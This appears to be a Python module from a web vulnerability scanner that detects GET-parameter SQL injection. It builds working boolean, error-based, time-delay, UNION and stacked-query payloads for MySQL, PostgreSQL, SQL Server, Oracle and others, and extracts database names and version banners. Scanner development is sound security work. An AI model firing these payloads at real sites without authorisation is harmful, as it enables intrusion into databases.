"""Native, bounded GET SQL injection assessment techniques.

Payload construction and evidence decisions are independent of the crawler.
The caller injects SWARM's scoped HTTP transport for every active request.
"""
from __future__ import annotations

import hashlib
import json
import re
import statistics
import time
from dataclasses import dataclass, field
from typing import Callable
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from swarm.engines.scanner.engine import ScannerFinding, ScannerObservation
from swarm.engines.sql.signals import analyze_sql_error_signals

MAX_UNION_COLUMNS = 20
MAX_SELECTED_DUMP_COLUMNS = 100
MAX_BOOLEAN_METADATA_REQUESTS = 1200
MAX_BOOLEAN_EXPLORER_REQUESTS = 3600
MAX_POSTGRESQL_CATALOG_REQUESTS = 7000
MIN_TIME_DELTA_MS = 1500
_MARKER = "SWARM_UNION_7F3A91"
_SENSITIVE = re.compile(r"(?:pass(?:word)?|secret|token|csrf|session|auth|cookie|api[_-]?key|credential)", re.I)
_DBMS_TIME = {
    "mysql": " AND SLEEP(2)",
    "postgresql": " AND (SELECT 1 FROM pg_sleep(2)) IS NULL",
    "microsoft_sql_server": "; WAITFOR DELAY '0:0:2'--",
    "oracle": " AND 1=DBMS_PIPE.RECEIVE_MESSAGE('SWARM',2)",
}
_DBMS_DATABASE = {
    "mysql": "CONCAT('SWARM_DATABASE:',DATABASE())",
    "postgresql": "'SWARM_DATABASE:'||current_database()",
    "microsoft_sql_server": "'SWARM_DATABASE:'+DB_NAME()",
    "oracle": "'SWARM_DATABASE:'||(SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual)",
    "ibm_db2": "'SWARM_DATABASE:'||CURRENT SERVER",
}
_DBMS_VERSION = {
    "mysql": "CONCAT('SWARM_VERSION:',VERSION())",
    "postgresql": "'SWARM_VERSION:'||version()",
    "microsoft_sql_server": "'SWARM_VERSION:'+@@VERSION",
    "oracle": "'SWARM_VERSION:'||(SELECT banner FROM v$version WHERE ROWNUM=1)",
    "sqlite": "'SWARM_VERSION:'||sqlite_version()",
    "ibm_db2": "'SWARM_VERSION:'||(SELECT SERVICE_LEVEL FROM TABLE (ENV_GET_INST_INFO()) AS T)",
}

@dataclass(frozen=True, slots=True)
class SqlParameterContext:
    name: str
    original_value: str
    context: str

@dataclass(frozen=True, slots=True)
class SqlAssessmentResult:
    findings: tuple[ScannerFinding, ...]
    fingerprint: str
    fingerprint_confidence: str
    techniques_run: tuple[str, ...]
    payload_events: tuple[dict, ...]
    report: dict = field(default_factory=dict)


def classify_parameter_context(name: str, value: str) -> SqlParameterContext:
    if not isinstance(name, str) or not name or len(name) > 256 or _SENSITIVE.search(name):
        raise ValueError("Invalid or sensitive parameter name.")
    if not isinstance(value, str) or not value or len(value) > 128 or not value.isascii():
        raise ValueError("Unsupported parameter value.")
    if re.fullmatch(r"-?\d+(?:\.\d+)?", value):
        context = "numeric"
    elif value.startswith('"') and value.endswith('"'):
        context = "double_quoted_string"
    elif value.startswith("'") and value.endswith("'"):
        context = "single_quoted_string"
    elif re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9._-]{0,127}", value):
        context = "unquoted_token"
    else:
        context = "other"
    return SqlParameterContext(name, value, context)


def _boolean_pairs(context: SqlParameterContext, dbms: str | None):
    if context.context == "numeric":
        pairs = [
            # Numeric-looking HTTP values are frequently interpolated into
            # quoted SQL string literals by application code. Prefer that
            # context first; retain numeric predicates as a fallback.
            ("single_quoted_string_boolean_pair", "' AND '1'='1", "' AND '1'='2"),
            ("numeric_and", " AND 1=1", " AND 1=2"),
        ]
    elif context.context in {"single_quoted_string", "double_quoted_string"}:
        q = "'" if context.context == "single_quoted_string" else '"'
        pairs = [(f"{context.context}_boolean_pair", f"{q} AND {q}1{q}={q}1", f"{q} AND {q}1{q}={q}2")]
    elif context.context == "unquoted_token":
        pairs = [
            ("unquoted_token_boolean_pair", " AND 1=1", " AND 1=2"),
            ("single_quoted_string_boolean_pair", "' AND '1'='1", "' AND '1'='2"),
        ]
    else:
        pairs = [("other_boolean_pair", " AND 1=1", " AND 1=2")]
    # Add a small, DBMS-aware predicate family. Keep the number of probes
    # bounded; these are syntax alternatives, not a blind payload wordlist.
    from swarm.engines.sql.dbms import get_boolean_predicate_profiles

    for profile in get_boolean_predicate_profiles():
        if dbms is None or dbms == profile.key:
            pairs.append((
                profile.technique_name,
                profile.true_suffix,
                profile.false_suffix,
            ))
    if dbms == "mysql":
        if context.context in {"single_quoted_string", "unquoted_token"}:
            pairs.append(("mysql_or_boolean_pair", "' OR '1'='1", "' OR '1'='2"))
            pairs.append(("mysql_or_boolean_comment_pair",
                          "' OR '1'='1'-- ", "' OR '1'='2'-- "))
        elif context.context == "double_quoted_string":
            pairs.append(("mysql_or_boolean_pair", '" OR "1"="1', '" OR "1"="2'))
            pairs.append(("mysql_or_boolean_comment_pair",
                          '" OR "1"="1"-- ', '" OR "1"="2"-- '))
        else:
            pairs.append(("mysql_or_boolean_pair", " OR 1=1", " OR 1=2"))
            pairs.append(("mysql_or_boolean_comment_pair",
                          " OR 1=1-- ", " OR 1=2-- "))
        pairs.append(("mysql_hash_comment", " AND 1=1 #", " AND 1=2 #"))
        if context.context in {"single_quoted_string", "unquoted_token"}:
            pairs.append(("mysql_inline_scalar_subquery", "' AND (SELECT 1)=1", "' AND (SELECT 1)=2"))
        else:
            pairs.append(("mysql_inline_scalar_subquery", " AND (SELECT 1)=1", " AND (SELECT 1)=2"))
        pairs.append(("mysql_inline_comment_separator", " AND/**/1=1", " AND/**/1=2"))
    elif dbms in {"postgresql", "oracle", "sqlite", "ibm_db2"}:
        pairs.append(("ansi_line_comment", " AND 1=1-- ", " AND 1=2-- "))
    elif dbms == "microsoft_sql_server":
        pairs.append(("mssql_line_comment", " AND 1=1--", " AND 1=2--"))
    return tuple(pairs)


def _make_url(url: str, parameter: str, replacement: str) -> str:
    parts = urlsplit(url)
    pairs = parse_qsl(parts.query, keep_blank_values=True, max_num_fields=256)
    indices = [i for i, (name, _value) in enumerate(pairs) if name == parameter]
    if not indices:
        raise ValueError("Selected parameter is absent from URL.")
    pairs[indices[0]] = (parameter, replacement)
    return urlunsplit((parts.scheme, parts.netloc, parts.path or "/", urlencode(pairs), ""))


def _digest(observation: ScannerObservation, original: str, tested: str) -> str:
    from html import escape as html_escape
    from html import unescape
    from urllib.parse import quote, quote_plus

    body = unescape(observation.body.decode("utf-8", errors="replace"))
    # Normalize complete reflected input in raw, URL-encoded and HTML forms.
    # PHP templates often echo the selected value through htmlspecialchars(),
    # which must not make identical database results look different.
    for value in sorted({original, tested}, key=len, reverse=True):
        if not value:
            continue
        forms = {
            value,
            quote(value, safe=""),
            quote_plus(value),
            value.replace(" ", "%20"),
            value.replace(" ", "+"),
            html_escape(value, quote=True),
            html_escape(value, quote=False),
        }
        for reflected in sorted((form for form in forms if form), key=len, reverse=True):
            body = body.replace(reflected, "<SWARM-INPUT>")
    return hashlib.sha256(body.encode("utf-8")).hexdigest()


_SQL_ERROR_TEXT = re.compile(
    r"(?:SQL syntax|syntax error|SQLSTATE|mysql_fetch|mysqli?_|PDOException|"
    r"unterminated quoted|near .{0,160} at line \d+|Illegal mix of collations|"
    r"different number of columns)",
    re.I,
)


def _body_has_sql_error(body_text: str) -> bool:
    """Recognize explicit database errors, including errors that quote a payload."""
    from swarm.engines.sql.signals import analyze_sql_error_signals

    if _SQL_ERROR_TEXT.search(body_text):
        return True
    return bool(analyze_sql_error_signals(body_text).signals)


def _strip_reflected_value(body_text: str, submitted_value: str) -> str:
    """Remove known encodings of the complete submitted payload from a response."""
    from html import escape as html_escape
    from html import unescape
    from urllib.parse import quote, quote_plus, unquote, unquote_plus

    body = unescape(body_text)
    if not submitted_value:
        return body
    reflected_forms = {
        submitted_value,
        quote(submitted_value, safe=""),
        quote_plus(submitted_value),
        unquote(submitted_value),
        unquote_plus(submitted_value),
        html_escape(submitted_value, quote=True),
        html_escape(submitted_value, quote=False),
        submitted_value.replace(" ", "%20"),
        submitted_value.replace(" ", "+"),
    }
    for reflected in sorted((item for item in reflected_forms if item), key=len, reverse=True):
        body = body.replace(reflected, "")
    return body


def _extract_marker_value(
    observation: ScannerObservation,
    marker: str,
    submitted_value: str,
    *,
    allow_empty: bool = False,
) -> str | None:
    """Extract a unique marker value only from a non-error, non-reflected result."""
    if not 200 <= observation.status_code < 300:
        return None
    from html import unescape

    body = unescape(observation.body.decode("utf-8", errors="replace"))
    if _body_has_sql_error(body):
        return None
    body = _strip_reflected_value(body, submitted_value)
    matches = list(re.finditer(re.escape(marker), body, re.I))
    if not matches:
        return None
    values: set[str] = set()
    for match in matches:
        tail = body[match.end():]
        value = re.split(r"[<\r\n]", tail, maxsplit=1)[0]
        value = " ".join(value.split()).strip()[:4096]
        values.add(value)
    if len(values) != 1:
        return None
    value = next(iter(values))
    if not value and not allow_empty:
        return None
    return value


def _union_marker_is_query_result(
    observation: ScannerObservation, submitted_value: str, marker: str = _MARKER
) -> bool:
    """Reject a UNION canary that is present only because of reflection or an error."""
    from html import unescape

    raw_body = observation.body.decode("utf-8", errors="replace")
    if _body_has_sql_error(raw_body):
        return False
    body = unescape(raw_body)
    if marker not in body:
        return False
    # Remove complete reflected request fragments before checking whether the
    # canary remains. A page may echo the submitted input and independently
    # render a database result; rejecting the entire response would hide that
    # valid result. If the marker exists only inside the reflected fragment,
    # it disappears here and the probe is rejected.
    result_body = _strip_reflected_value(body, submitted_value)
    return marker in result_body


def _error_marker_is_evaluated(
    observation: ScannerObservation, submitted_value: str, marker: str
) -> bool:
    """Require an explicit DBMS expression-error marker outside reflected input."""
    from html import unescape

    raw_body = observation.body.decode("utf-8", errors="replace")
    body = unescape(raw_body)
    if not re.search(r"XPATH syntax error", body, re.I):
        return False
    if marker not in _strip_reflected_value(body, submitted_value):
        return False
    return True


def _mysql_error_database_result_value(
    observation: ScannerObservation, submitted_value: str,
) -> str | None:
    """Extract only a bounded hex scalar carried by a MySQL XPATH expression error."""
    from html import unescape

    raw_body = observation.body.decode("utf-8", errors="replace")
    body = unescape(raw_body)
    if not re.search(r"XPATH syntax error", body, re.I):
        return None
    result_body = _strip_reflected_value(body, submitted_value)
    match = re.search(
        r"SWARM_ERR_BEGIN:((?:[0-9a-fA-F]{2}){1,64}):SWARM_ERR_END",
        result_body,
    )
    if match is None or len(re.findall(
        r"SWARM_ERR_BEGIN:((?:[0-9a-fA-F]{2}){1,64}):SWARM_ERR_END",
        result_body,
    )) != 1:
        return None
    try:
        value = bytes.fromhex(match.group(1)).decode("utf-8")
    except (ValueError, UnicodeDecodeError):
        return None
    if not value or len(value) > 64 or any(
        ord(char) < 32 or ord(char) == 127 for char in value
    ):
        return None
    return value

def enumerate_mysql_error_database(
    url: str, parameter: str, request: Callable[[str], ScannerObservation], *,
    baseline: ScannerObservation, probe_callback: Callable[[dict], None] | None = None,
) -> MySQLMetadataResult:
    """Reverify a MySQL XPATH error channel and return only DATABASE()."""
    pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True, max_num_fields=256)
    selected = next((value for name, value in pairs if name == parameter), None)
    if selected is None:
        raise ValueError("Selected parameter is absent from URL.")
    context = classify_parameter_context(parameter, selected)
    expression = (
        "EXTRACTVALUE(1,CONCAT(0x7e,'SWARM_ERR_BEGIN:',HEX(DATABASE()),':SWARM_ERR_END'))"
    )
    if context.context in {"single_quoted_string", "unquoted_token"}:
        payload = selected + "' AND " + expression + "-- "
    elif context.context == "double_quoted_string":
        payload = selected + '" AND ' + expression + "-- "
    else:
        payload = selected + " AND " + expression

    recovered = []
    for repetition in (1, 2):
        observation = request(_make_url(url, parameter, payload))
        value = _mysql_error_database_result_value(observation, payload)
        if probe_callback is not None:
            probe_callback({
                "phase": "probe", "technique": "enumeration",
                "repetition": repetition, "status": observation.status_code,
                "duration_ms": observation.duration_ms,
                "response_bytes": observation.response_bytes,
                "outcome": "response_captured" if value else "unclassified_response",
                "failure_reason": "" if value else "Repeatable MySQL XPATH database marker was not recovered.",
            })
        recovered.append(value)
    if recovered[0] is None or recovered[0] != recovered[1]:
        raise ValueError(
            "MySQL error-based database identification failed fresh repeatability verification."
        )
    database_name = recovered[0]
    return MySQLMetadataResult(
        database_name=database_name, schemas=(database_name,), tables=(),
        columns=(), evidence=({
            "source": "current-database scalar",
            "dbms_profile": "mysql",
            "channel": "error-based",
        },), extraction_mode="error-mysql",
    )


def _finding(url: str, parameter: str, title: str, severity: str, confidence: int,
             summary: str, evidence: dict) -> ScannerFinding:
    p = urlsplit(url)
    endpoint = urlunsplit((p.scheme, p.netloc, p.path or "/", "", ""))
    return ScannerFinding("sql_injection", title, severity, confidence, endpoint,
                          parameter, summary, json.dumps(evidence, separators=(",", ":")))


def _body_reflects_value(body_text: str, sent_value: str) -> bool:
    """Return True when any common encoding of the complete input is in the body."""
    if not sent_value:
        return False
    from html import escape as html_escape
    from html import unescape
    from urllib.parse import quote, quote_plus

    body = unescape(body_text)
    forms = {
        sent_value,
        quote(sent_value, safe=""),
        quote_plus(sent_value),
        sent_value.replace(" ", "%20"),
        sent_value.replace(" ", "+"),
        html_escape(sent_value, quote=True),
        html_escape(sent_value, quote=False),
    }
    return any(form and form in body for form in forms)


def _probe_characteristics(
    observation: ScannerObservation, sent_value: str | None
) -> tuple[str, str, bool]:
    """Describe one response for bounded, non-sensitive live Activity messages."""
    if not 200 <= observation.status_code < 400:
        return "http_error", f"HTTP status {observation.status_code}", False
    body_text = observation.body.decode("utf-8", errors="replace")
    has_dbms_error = _body_has_sql_error(body_text) or bool(
        analyze_sql_error_signals(body_text).signals
    )
    if has_dbms_error:
        return "dbms_error_response", "Response contained database error text", True
    if sent_value and _body_reflects_value(body_text, sent_value):
        return "response_captured_with_reflection", "", True
    return "response_captured", "", has_dbms_error


def _statistics_summary(values: list[int]) -> dict:
    if not values:
        return {"min": 0, "max": 0, "median": 0}
    return {
        "min": min(values),
        "max": max(values),
        "median": round(float(statistics.median(values)), 1),
    }


def assess_get_parameter(url: str, parameter: str, baseline: ScannerObservation,
                         request: Callable[[str], ScannerObservation], *,
                         dbms: str | None = None,
                         payload_callback: Callable[[str, str, int, int], None] | None = None,
                         probe_callback: Callable[[dict], None] | None = None
                         ) -> SqlAssessmentResult:
    """Run repeatable boolean/error/timing probes, bounded UNION marker tests,
    and metadata-only version discovery. Never queries application tables.

    ``payload_callback`` keeps the original four-argument probe callback.
    ``probe_callback`` receives bounded response metadata (status, size,
    duration, outcome and failure explanation) for live operator progress.
    """
    pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True, max_num_fields=256)
    selected = next((v for k, v in pairs if k == parameter), None)
    if selected is None:
        raise ValueError("Selected parameter is absent from URL.")
    context = classify_parameter_context(parameter, selected)
    vendor = dbms if dbms in _DBMS_VERSION else None
    findings, events, techniques = [], [], []
    filtered_statuses: set[int] = set()
    filtered_techniques: set[str] = set()
    started_at = time.monotonic()
    technique_records: dict[str, dict] = {}
    filtered_codes = {403, 406, 429, 503}

    def ensure_record(technique: str) -> dict:
        return technique_records.setdefault(technique, {
            "technique": technique,
            "status": "negative",
            "requests": 0,
            "statuses": set(),
            "response_bytes": [],
            "durations_ms": [],
            "failure_reasons": [],
            "details": {},
        })

    def record_response(
        technique: str, repetition: int, observation: ScannerObservation,
        sent_value: str | None, *, notify_payload: bool, notify_probe: bool = True,
    ) -> None:
        record = ensure_record(technique)
        record["requests"] += 1
        record["statuses"].add(observation.status_code)
        record["response_bytes"].append(observation.response_bytes)
        record["durations_ms"].append(observation.duration_ms)
        outcome, failure_reason, _has_error = _probe_characteristics(
            observation, sent_value
        )
        if notify_probe and probe_callback is not None:
            probe_callback({
                "phase": "probe",
                "technique": technique,
                "repetition": repetition,
                "status": observation.status_code,
                "duration_ms": observation.duration_ms,
                "response_bytes": observation.response_bytes,
                "outcome": outcome,
                "failure_reason": failure_reason[:240],
            })
        if notify_payload and payload_callback is not None and sent_value is not None:
            payload_callback(technique, sent_value, repetition, observation.status_code)

    def finish_technique(
        technique: str, status: str, failure_reason: str = "", **details
    ) -> None:
        record = ensure_record(technique)
        record["status"] = status
        if failure_reason and failure_reason not in record["failure_reasons"]:
            record["failure_reasons"].append(failure_reason[:240])
        record["details"].update(details)

    def send(value: str, technique: str, repetition: int) -> ScannerObservation:
        observation = request(_make_url(url, parameter, value))
        if observation.status_code in filtered_codes:
            filtered_statuses.add(observation.status_code)
            filtered_techniques.add(technique)
        events.append({
            "technique": technique, "parameter": parameter, "payload": value,
            "repetition": repetition, "status": observation.status_code,
            "duration_ms": observation.duration_ms,
            "response_bytes": observation.response_bytes,
        })
        record_response(technique, repetition, observation, value, notify_payload=True)
        return observation

    # Boolean differential across the parameter's inferred input context.
    boolean_confirmed_pair: str | None = None
    boolean_true_suffix: str | None = None
    boolean_false_suffix: str | None = None
    boolean_false_hash: str | None = None
    boolean_pairs = _boolean_pairs(context, vendor)
    for pair_name, true_suffix, false_suffix in boolean_pairs:
        true_value, false_value = selected + true_suffix, selected + false_suffix
        true_obs, false_obs = [], []
        for repetition in (1, 2):
            true_obs.append(send(true_value, "boolean", repetition))
            false_obs.append(send(false_value, "boolean", repetition))
        base_hash = _digest(baseline, selected, selected)
        true_hashes = [_digest(x, selected, true_value) for x in true_obs]
        false_hashes = [_digest(x, selected, false_value) for x in false_obs]
        if (all(x.status_code == baseline.status_code for x in (*true_obs, *false_obs))
            and true_hashes[0] == true_hashes[1] == base_hash
            and false_hashes[0] == false_hashes[1]
            and false_hashes[0] != base_hash):
            boolean_confirmed_pair = pair_name
            boolean_true_suffix = true_suffix
            boolean_false_suffix = false_suffix
            boolean_false_hash = false_hashes[0]
            findings.append(_finding(url, parameter, f"Boolean SQL injection ({context.context})",
                "high", 90, "Repeated true predicates matched the baseline; repeated false predicates produced a stable differential.",
                {"method":"GET","detection":"active_boolean_differential",
                 "technique":pair_name,"context":context.context,
                 "boolean_true_suffix":true_suffix,"boolean_false_suffix":false_suffix,
                 "baseline_status":baseline.status_code,
                 "true_statuses":[x.status_code for x in true_obs],
                 "false_statuses":[x.status_code for x in false_obs],
                 "baseline_normalized_sha256":base_hash,"true_normalized_sha256":true_hashes,
                 "false_normalized_sha256":false_hashes,
                 "true_matches_baseline":True,
                 "repeatable":True,"payload_values_stored":False}))
            break
    techniques.append("boolean")
    finish_technique(
        "boolean",
        "confirmed" if boolean_confirmed_pair else
        "inconclusive" if "boolean" in filtered_techniques else "negative",
        "" if boolean_confirmed_pair else
        ("HTTP filtering/rate limiting interfered with Boolean probes." if "boolean" in filtered_techniques
         else "No repeatable true/false response differential across the tested predicate variants."),
        context=context.context,
        baseline_status=baseline.status_code,
        tested_variants=len(boolean_pairs),
        confirmed_variant=boolean_confirmed_pair,
    )

    # Correlate newly introduced, repeatable DBMS error signatures.
    base_body = baseline.body.decode("utf-8", errors="replace")
    base_signals = analyze_sql_error_signals(base_body).signals
    base_keys = {(x.vendor, x.signature) for x in base_signals}
    base_vendors = {signal.vendor for signal in base_signals}
    # One explicit vendor-specific signature is enough to select that
    # dialect's bounded verification probes, but it is not enough to call the
    # fingerprint probable. Keep confidence separate from probe selection:
    # a successful independent active technique supplies SQLi evidence, while
    # the DBMS label remains "possible" until a second signature is observed.
    candidate_vendor = next(iter(base_vendors)) if len(base_vendors) == 1 else None
    if vendor is None and candidate_vendor is not None:
        vendor = candidate_vendor
    new_signals = {}
    error_statuses = []
    error_values = [selected + "'", selected + '"']
    error_marker_evaluated = False
    if vendor == "mysql":
        if context.context in {"single_quoted_string", "unquoted_token"}:
            error_values.append(selected + "' AND EXTRACTVALUE(1,CONCAT(0x7e,'SWARM_ERR_7F3A91'))-- ")
        else:
            error_values.append(selected + " AND EXTRACTVALUE(1,CONCAT(0x7e,'SWARM_ERR_7F3A91'))")
    for error_value in error_values:
        observations = [send(error_value, "error", n) for n in (1, 2)]
        error_statuses.extend(x.status_code for x in observations)
        filtered_statuses.update(
            x.status_code for x in observations if x.status_code in filtered_codes
        )
        signal_sets = [{(x.vendor, x.signature): x for x in
                        analyze_sql_error_signals(o.body.decode("utf-8", errors="replace")).signals}
                       for o in observations]
        for key in signal_sets[0].keys() & signal_sets[1].keys():
            if key not in base_keys:
                new_signals[key] = signal_sets[0][key]
        if "EXTRACTVALUE" in error_value and all(
            _error_marker_is_evaluated(item, error_value, "SWARM_ERR_7F3A91")
            for item in observations
        ):
            error_marker_evaluated = True
    error_confirmed = bool(new_signals)
    if new_signals:
        vendors = {x.vendor for x in new_signals.values()}
        if vendor is None and len(vendors) == 1:
            candidate_vendor = next(iter(vendors))
            vendor = candidate_vendor
        findings.append(_finding(url, parameter, "Possible DBMS-specific error SQLi", "high", 75,
            "A DBMS error signature appeared repeatedly after quote probes and was absent from baseline.",
            {"method":"GET","detection":"active_error_signal","technique":"repeatable_quote_error_probe",
             "dbms_signals":[{"vendor":x.vendor,"signature":x.signature} for x in new_signals.values()],
             "probe_statuses":error_statuses,"repeatable":True,"payload_values_stored":False,
             "confirmation":"candidate_requires_independent_verification"}))
    techniques.append("error")
    finish_technique(
        "error",
        "confirmed" if error_confirmed else
        "inconclusive" if "error" in filtered_techniques else "negative",
        "" if error_confirmed else
        ("HTTP filtering/rate limiting interfered with error probes." if "error" in filtered_techniques
         else ("The DBMS expression-error marker was observed, but no repeatable new DBMS error signature was accepted."
               if error_marker_evaluated else
               "No new repeatable DBMS error signature appeared after the quote or expression-error probes.")),
        dbms_signals=[
            {"vendor": x.vendor, "signature": x.signature} for x in new_signals.values()
        ],
        expression_marker_evaluated=error_marker_evaluated,
    )

    # Timing checks are only enabled for dialects with a delay primitive.
    if vendor in _DBMS_TIME:
        controls = []
        for repetition in (1, 2):
            control_observation = request(url)
            controls.append(control_observation.duration_ms)
            record_response(
                "time", 0, control_observation, selected, notify_payload=False
            )
        if vendor == "mysql":
            if context.context == "numeric":
                time_values = (
                    selected + _DBMS_TIME[vendor],
                    selected + "' AND SLEEP(2)-- ",
                )
            elif context.context == "unquoted_token":
                time_values = (
                    selected + "' AND SLEEP(2)-- ",
                    selected + _DBMS_TIME[vendor],
                )
            elif context.context == "double_quoted_string":
                time_values = (
                    selected + '" AND SLEEP(2)-- ',
                    selected + _DBMS_TIME[vendor],
                )
            else:
                time_values = (
                    selected + _DBMS_TIME[vendor],
                    selected + "' AND SLEEP(2)-- ",
                )
        else:
            time_values = (selected + _DBMS_TIME[vendor],)
        control_median = statistics.median(controls)
        stable_controls = max(controls) - min(controls) <= max(500, round(control_median * 0.5))
        time_confirmed = False
        delayed: list[ScannerObservation] = []
        delta = 0.0
        used_variant = 0
        for variant_index, time_value in enumerate(time_values, start=1):
            candidate_delayed = [
                send(time_value, "time", variant_index * 2 - 1),
                send(time_value, "time", variant_index * 2),
            ]
            delayed = candidate_delayed
            used_variant = variant_index
            delta = statistics.median(x.duration_ms for x in delayed) - control_median
            repeatable_delay = all(
                x.duration_ms - control_median >= MIN_TIME_DELTA_MS for x in delayed
            )
            if (
                stable_controls and repeatable_delay and delta >= MIN_TIME_DELTA_MS
                and all(x.status_code == baseline.status_code for x in delayed)
            ):
                time_confirmed = True
                break
        if time_confirmed:
            findings.append(_finding(url, parameter, f"Time-based blind SQLi ({vendor})", "high", 85,
                "Two delay probes exceeded paired baseline latency by the minimum timing threshold.",
                {"method":"GET","detection":"active_time_delay","technique":"time_based_blind",
                 "dbms":vendor,"baseline_durations_ms":controls,
                 "probe_durations_ms":[x.duration_ms for x in delayed],"delta_ms":round(delta),
                 "threshold_ms":MIN_TIME_DELTA_MS,"repeatable":True,"payload_values_stored":False}))
        techniques.append("time")
        time_status = "confirmed"
        time_failure = ""
        if not time_confirmed:
            if "time" in filtered_techniques:
                time_status = "inconclusive"
                time_failure = "HTTP filtering/rate limiting interfered with time-based probes."
            elif not stable_controls:
                time_status = "inconclusive"
                time_failure = "Paired baseline latency was unstable; timing result is inconclusive."
            else:
                time_status = "negative"
                time_failure = "Delay probes did not exceed the paired baseline threshold in both repetitions."
        finish_technique(
            "time", time_status, time_failure,
            dbms=vendor,
            baseline_durations_ms=controls,
            probe_durations_ms=[x.duration_ms for x in delayed],
            control_median_ms=round(float(control_median), 1),
            delta_ms=round(float(delta), 1),
            threshold_ms=MIN_TIME_DELTA_MS,
            repeatable=bool(time_confirmed),
            attempted_variants=used_variant if delayed else len(time_values),
        )
    else:
        finish_technique(
            "time", "skipped",
            "Skipped: no DBMS-specific delay primitive is available for the current profile.",
        )

    # Probe all UNION result positions together, so a marker in a later
    # rendered column is not missed. Numeric-looking values are also tested in
    # a quoted context because PHP/MySQL applications often bind them as strings.
    union_column_count = None
    union_visible_columns: tuple[int, ...] = ()
    union_quote_style: str | None = None
    union_probe_number = 0
    union_failure_reason = ""

    def request_union_shape(value: str) -> ScannerObservation:
        nonlocal union_probe_number
        union_probe_number += 1
        return send(value, "union", union_probe_number)

    if vendor == "mysql":
        union_shape = _discover_mysql_union_shape(
            selected, context, request_union_shape, baseline=baseline
        )
        if union_shape is not None:
            union_column_count, union_visible_columns, union_quote_style = union_shape
        else:
            union_failure_reason = (
                "No repeatable UNION canary was rendered across 1–20 columns and supported MySQL quoting contexts."
            )
    else:
        union_prefix = (
            selected + " UNION ALL SELECT " if context.context == "numeric"
            else selected + '" UNION ALL SELECT ' if context.context == "double_quoted_string"
            else selected + "' UNION ALL SELECT "
        )
        for columns in range(1, 6):
            expressions = [f"'{_MARKER}'"] + ["NULL"] * (columns - 1)
            union_value = union_prefix + ",".join(expressions) + "-- "
            observed = send(union_value, "union", columns)
            if (observed.status_code == baseline.status_code
                    and _union_marker_is_query_result(observed, union_value)):
                confirmation = send(union_value, "union", columns)
                if (confirmation.status_code == baseline.status_code
                        and _union_marker_is_query_result(confirmation, union_value)):
                    union_column_count = columns
                    union_visible_columns = (0,)
                    union_quote_style = _mysql_default_quote_style(context)
                    break
        if union_column_count is None:
            union_failure_reason = "No repeatable UNION marker was rendered across 1–5 columns."
    if union_column_count is not None:
        findings.append(_finding(url, parameter, f"UNION SQL injection ({union_column_count} columns)", "high", 90,
            "A repeatable canary was returned through one or more rendered UNION result columns.",
            {"method":"GET","detection":"active_union_marker","technique":"union_column_probe",
             "column_count":union_column_count,"visible_columns":[index + 1 for index in union_visible_columns],
             "quote_style":union_quote_style,"marker_reflected":True,"payload_values_stored":False}))
    techniques.append("union")
    finish_technique(
        "union",
        "confirmed" if union_column_count is not None else
        "inconclusive" if "union" in filtered_techniques else "negative",
        "" if union_column_count is not None else (
            "HTTP filtering/rate limiting interfered with UNION probes."
            if "union" in filtered_techniques else union_failure_reason
        ),
        column_count=union_column_count,
        visible_columns=[index + 1 for index in union_visible_columns],
        quote_style=union_quote_style,
    )

    # MySQL stacked-query capability check: a constant SELECT marker only.
    # No table access, writes, DDL, file functions, or data extraction.
    if vendor == "mysql":
        stacked_marker = "SWARM_STACKED_7F3A91"
        if context.context in {"single_quoted_string", "unquoted_token"}:
            stacked_value = selected + "';SELECT '" + stacked_marker + "'-- "
        else:
            stacked_value = selected + ";SELECT '" + stacked_marker + "'"
        stacked_observation = send(stacked_value, "stacked", 1)
        stacked_confirmed = _union_marker_is_query_result(
            stacked_observation, stacked_value, stacked_marker
        )
        if stacked_confirmed:
            findings.append(_finding(url, parameter, "MySQL stacked-query execution signal", "high", 85,
                "A read-only constant SELECT marker was returned after a stacked statement separator; no application data was queried.",
                {"method":"GET","detection":"mysql_stacked_constant_marker","technique":"stacked_read_only_select",
                 "marker_reflected":True,"read_only":True,"payload_values_stored":False}))
        techniques.append("stacked")
        finish_technique(
            "stacked",
            "confirmed" if stacked_confirmed else
            "inconclusive" if "stacked" in filtered_techniques else "negative",
            "" if stacked_confirmed else (
                "HTTP filtering/rate limiting interfered with the stacked marker probe."
                if "stacked" in filtered_techniques else
                "A read-only stacked constant SELECT marker was not returned outside reflected input or errors."
            ),
            read_only=True,
        )
    else:
        techniques.append("stacked")
        finish_technique(
            "stacked", "skipped",
            "Skipped: the read-only stacked marker check is MySQL-specific and no MySQL profile was selected.",
            read_only=True,
        )

    # Inline scalar-subquery syntax is tracked separately from simple predicates.
    techniques.append("inline")
    inline_tested = any("inline" in pair_name for pair_name, _t, _f in boolean_pairs)
    inline_confirmed = bool(
        boolean_confirmed_pair and "inline" in boolean_confirmed_pair
    )
    finish_technique(
        "inline",
        "confirmed" if inline_confirmed else
        "inconclusive" if "boolean" in filtered_techniques and inline_tested else
        "negative" if inline_tested else "skipped",
        "" if inline_confirmed else (
            "HTTP filtering/rate limiting interfered with inline predicate probes."
            if inline_tested and "boolean" in filtered_techniques else
            "Inline scalar/comment predicate variants did not produce a repeatable differential."
            if inline_tested else
            "Skipped: inline predicate variants were not available for the selected profile and context."
        ),
    )

    # Version-only metadata expression. No application table names or rows are queried.
    enumeration_attempted = False
    enumeration_version: str | None = None
    enumeration_database: str | None = None
    enumeration_confirmed = False
    enumeration_failure = ""
    if vendor == "mysql" and union_column_count is not None:
        enumeration_attempted = True
        version_expr = _DBMS_VERSION[vendor]
        version_value = _mysql_metadata_union_value(
            selected, context, version_expr, union_column_count,
            quote_style=union_quote_style, expression_index=union_visible_columns[0],
        )
        version_values = []
        for repetition in (1, 2):
            observed = send(version_value, "enumeration", repetition)
            if vendor == "mysql":
                extracted = _extract_marker_value(
                    observed, "SWARM_VERSION:", version_value
                )
            else:
                extracted = _extract_marker_value(
                    observed, "SWARM_VERSION:", version_value
                )
            version_values.append(extracted)
        if version_values[0] is not None and version_values[0] == version_values[1]:
            banner = " ".join(version_values[0].split())[:160]
            enumeration_version = banner
            enumeration_confirmed = True
            findings.append(_finding(url, parameter, f"DBMS version metadata exposed ({vendor})", "info", 80,
                "A DBMS version expression was evaluated and its banner reflected; no application records were queried.",
                {"method":"GET","detection":"dbms_version_metadata","technique":"version_banner",
                 "dbms":vendor,"version_banner":banner,"payload_values_stored":False}))
